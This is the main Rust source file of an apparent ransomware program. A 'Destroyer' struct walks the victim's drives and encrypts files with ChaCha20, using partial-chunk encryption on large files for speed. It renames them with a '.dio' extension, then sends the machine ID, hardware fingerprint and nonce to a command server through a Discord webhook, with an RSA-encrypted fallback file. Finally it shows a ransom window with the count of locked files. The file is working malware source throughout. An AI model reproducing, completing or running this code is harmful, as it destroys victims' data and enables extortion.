// #![windows_subsystem = "windows"]
mod Helper;
mod c2;
mod gui;

use crate::c2::c2_manager::{Counter, ExfilPayload};
use crate::c2::discord::DiscordChannel;
use crate::c2::fallback::Fallback;
use crate::gui::window::GUI_window;

use chacha20::{
    ChaCha20,
    cipher::{KeyIvInit, StreamCipher, StreamCipherSeek},
};
use eframe::egui::Color32;
use rand::RngExt;
use sha2::{Digest, Sha256};
use std::io::{Read, Seek, SeekFrom, Write};
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, Mutex};
use std::thread;
use std::time::Duration;
use zeroize::Zeroize;

include!(concat!(env!("OUT_DIR"), "/rsa_pub.rs"));

macro_rules! debug_println {
    ($($arg:tt)*) => {
        #[cfg(debug_assertions)]
        println!($($arg)*);
    };
}

const ENCRYPT_THROTTLE_MS: u64 = 1;
const MAX_ENCRYPT_WORKERS: usize = 6;
const CHANNEL_CAPACITY: usize = 1024;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum EncryptionMode {
    Full,
    PartialSmallChunks,
    PartialLargeChunks,
}

impl EncryptionMode {
    fn get(size_bytes: u64) -> Self {
        let mb = size_bytes / (1024 * 1024);
        match mb {
            0..=2 => Self::Full,
            3..=10 => Self::PartialSmallChunks,
            _ => Self::PartialLargeChunks,
        }
    }
}

#[derive(Debug, Default)]
struct CounterShared {
    data_size: AtomicU64,
    files_locked: AtomicU64,
}

impl CounterShared {
    fn new() -> Self {
        Self::default()
    }

    fn increment(&self, size: u64) {
        self.data_size.fetch_add(size, Ordering::Relaxed);
        self.files_locked.fetch_add(1, Ordering::Relaxed);
    }

    fn snapshot(&self) -> Counter {
        let mut c = Counter::new();
        c.data_size = self.data_size.load(Ordering::Relaxed);
        c.files_locked = self.files_locked.load(Ordering::Relaxed);
        c
    }
}

#[derive(Debug)]
struct Destroyer {
    public_key: &'static str,
    white_list_extensions: Vec<String>,
    gen_file_extension: String,
    exfil_payload: ExfilPayload,
    counter: Arc<CounterShared>,
}

impl Destroyer {
    fn new(public_key: &'static str, gen_file_extension: String) -> Destroyer {
        let mut nonce = [0u8; 12];
        rand::rng().fill(&mut nonce);
        let nonce_hex = hex::encode(nonce);

        Destroyer {
            public_key,
            white_list_extensions: Helper::global_var::white_list(),
            gen_file_extension,
            exfil_payload: ExfilPayload {
                machine_identifier: Helper::rand::random_hex(32),
                machine_hardware_id: device_fingerprint::generate(),
                nonce_hex,
                counter: Counter::new(),
            },
            counter: Arc::new(CounterShared::new()),
        }
    }

    fn already_effected() -> bool {
        match Helper::files_io::fallback_file() {
            Some(path) => path.exists(),
            None => false,
        }
    }

    fn derive_file_key(&self, file: &Path, nonce: &[u8; 12]) -> [u8; 32] {
        let canonical = file
            .to_string_lossy()
            .trim_end_matches(".dio")
            .to_lowercase();

        let mut hasher = Sha256::new();
        hasher.update(self.exfil_payload.machine_identifier.as_bytes());
        hasher.update(self.exfil_payload.machine_hardware_id.as_bytes());
        hasher.update(nonce);
        hasher.update(canonical.as_bytes());
        let out = hasher.finalize();
        let mut key = [0u8; 32];
        key.copy_from_slice(&out);
        key
    }

    fn nonce_bytes(&self) -> Result<[u8; 12], ()> {
        let v = hex::decode(&self.exfil_payload.nonce_hex).map_err(|_| ())?;
        if v.len() != 12 {
            return Err(());
        }
        let mut buf = [0u8; 12];
        buf.copy_from_slice(&v);
        Ok(buf)
    }

    fn run_parallel(self: &Arc<Self>) {
        if Destroyer::already_effected() {
            std::process::exit(0);
        }

        let nonce = match self.nonce_bytes() {
            Ok(n) => n,
            Err(_) => std::process::exit(1),
        };

        let roots = Helper::finder::collect_roots();
        debug_println!("roots: {:?}", roots);
        debug_println!("extensions: {:?}", self.white_list_extensions);

        let rx = Helper::finder::walk_roots_parallel(
            roots,
            self.white_list_extensions.clone(),
            CHANNEL_CAPACITY,
        );

        let worker_count = thread::available_parallelism()
            .map(|n| n.get().min(MAX_ENCRYPT_WORKERS))
            .unwrap_or(4)
            .max(2);
        debug_println!("spawning {} encrypt workers", worker_count);

        let rx = Arc::new(Mutex::new(rx));
        let mut handles = Vec::with_capacity(worker_count);

        for _ in 0..worker_count {
            let rx = Arc::clone(&rx);
            let this = Arc::clone(self);
            let nonce = nonce;

            handles.push(thread::spawn(move || {
                #[cfg(windows)]
                unsafe {
                    use windows::Win32::System::Threading::{
                        GetCurrentThread, SetThreadPriority, THREAD_PRIORITY_BELOW_NORMAL,
                    };
                    let _ = SetThreadPriority(
                        GetCurrentThread(),
                        THREAD_PRIORITY_BELOW_NORMAL,
                    );
                }

                loop {
                    let file = match rx.lock().unwrap().recv() {
                        Ok(f) => f,
                        Err(_) => break,
                    };
                    this.encrypt(file, &nonce);
                    if ENCRYPT_THROTTLE_MS > 0 {
                        thread::sleep(Duration::from_millis(ENCRYPT_THROTTLE_MS));
                    }
                }
            }));
        }

        for h in handles {
            let _ = h.join();
        }

        debug_println!(
            "done: {} files, {} bytes",
            self.counter.files_locked.load(Ordering::Relaxed),
            self.counter.data_size.load(Ordering::Relaxed)
        );
    }

    fn encrypt(&self, file: PathBuf, nonce: &[u8; 12]) {
        debug_println!("Encrypting file: {:?}", file);
        let file_size = match std::fs::metadata(&file) {
            Ok(m) if m.is_file() => m.len(),
            _ => return,
        };
        if file_size == 0 {
            return;
        }

        let mut encryption_mode = EncryptionMode::get(file_size);
        let ext = Helper::files_io::get_file_extension(&file);
        if Helper::global_var::encrypt_all().iter().any(|b| b == &ext) {
            encryption_mode = EncryptionMode::Full;
        }

        let key = self.derive_file_key(&file, nonce);
        if let Err(e) = Self::apply_encryption(&file, &key, nonce, file_size, &encryption_mode) {
            debug_println!("apply_encryption failed for {:?}: {}", file, e);
            return;
        }

        let mut new_path = file.clone();
        let new_name = format!(
            "{}.{}",
            file.file_name().unwrap().to_string_lossy(),
            self.gen_file_extension.trim_start_matches('.'),
        );
        new_path.set_file_name(new_name);

        if new_path.exists() {
            let _ = std::fs::remove_file(&new_path);
        }
        if let Err(e) = std::fs::rename(&file, &new_path) {
            debug_println!("rename failed {:?} -> {:?}: {}", file, new_path, e);
            return;
        }
        self.counter.increment(file_size);
    }

    fn apply_encryption(
        file: &Path,
        key: &[u8; 32],
        nonce: &[u8; 12],
        file_size: u64,
        mode: &EncryptionMode,
    ) -> Result<(), std::io::Error> {
        use std::fs::OpenOptions;

        let chunks: Vec<(u64, usize)> = match mode {
            EncryptionMode::Full => vec![(0, file_size as usize)],
            EncryptionMode::PartialSmallChunks => {
                let cs = 32 * 1024u64;
                vec![
                    (0, cs.min(file_size) as usize),
                    (
                        (file_size / 4).min(file_size.saturating_sub(cs)),
                        cs.min(file_size) as usize,
                    ),
                    (
                        (file_size / 2).min(file_size.saturating_sub(cs)),
                        cs.min(file_size) as usize,
                    ),
                ]
            }
            EncryptionMode::PartialLargeChunks => {
                let cs = 64 * 1024u64;
                let mut v = Vec::with_capacity(5);
                for pct in [0u64, 20, 40, 60, 80] {
                    let off = (file_size * pct / 100).min(file_size.saturating_sub(cs));
                    v.push((off, cs.min(file_size) as usize));
                }
                v
            }
        };

        let mut reads: Vec<(u64, Vec<u8>)> = Vec::with_capacity(chunks.len());
        {
            let mut f = OpenOptions::new().read(true).open(file)?;
            for (offset, len) in chunks {
                if len == 0 || offset >= file_size {
                    continue;
                }
                let len = len.min((file_size - offset) as usize);
                if len == 0 {
                    continue;
                }
                let mut buf = vec![0u8; len];
                f.seek(SeekFrom::Start(offset))?;
                f.read_exact(&mut buf)?;
                reads.push((offset, buf));
            }
        }

        let mut cipher = ChaCha20::new(key.into(), nonce.into());
        for (offset, buf) in reads.iter_mut() {
            cipher.seek(*offset);
            cipher.apply_keystream(buf);
        }

        let mut f = OpenOptions::new().write(true).open(file)?;
        for (offset, buf) in reads {
            f.seek(SeekFrom::Start(offset))?;
            f.write_all(&buf)?;
        }

        Ok(())
    }

    fn send_to_c2(&self) {
        let mut payload = self.exfil_payload.clone();
        payload.counter = self.counter.snapshot();

        let mut c2 = c2::c2_manager::C2::new();
        let mut discord_url = Helper::global_var::webhook_url();
        debug_println!("webhook_url: {:?}", discord_url);

        if !discord_url.is_empty() {
            c2 = c2.with(Box::new(DiscordChannel {
                url: discord_url.clone(),
            }));
        }

        if let Some(path) = Helper::files_io::fallback_file() {
            c2 = c2.fallback(Box::new(Fallback {
                path,
                public_key: self.public_key,
            }));
        }

        let _ = c2.send(&payload);
        c2.destroy();
        discord_url.zeroize();
    }
}

fn main() {
    #[cfg(windows)]
    unsafe {
        std::env::set_var("WGPU_BACKEND", "dx12");
    }

    let destroyer = Arc::new(Destroyer::new(rsa_public_key(), ".dio".to_string()));
    destroyer.run_parallel();

    destroyer.send_to_c2();

    let files = destroyer.counter.files_locked.load(Ordering::Relaxed);
    let bytes = destroyer.counter.data_size.load(Ordering::Relaxed);

    if files >= 1 {
        GUI_window::new(
            destroyer.exfil_payload.machine_hardware_id.clone(),
            Color32::from_rgb(255, 214, 34),
        )
        .with_stats(files, bytes)
        .build_gui();
    }

    thread::sleep(Duration::from_secs(5000));
}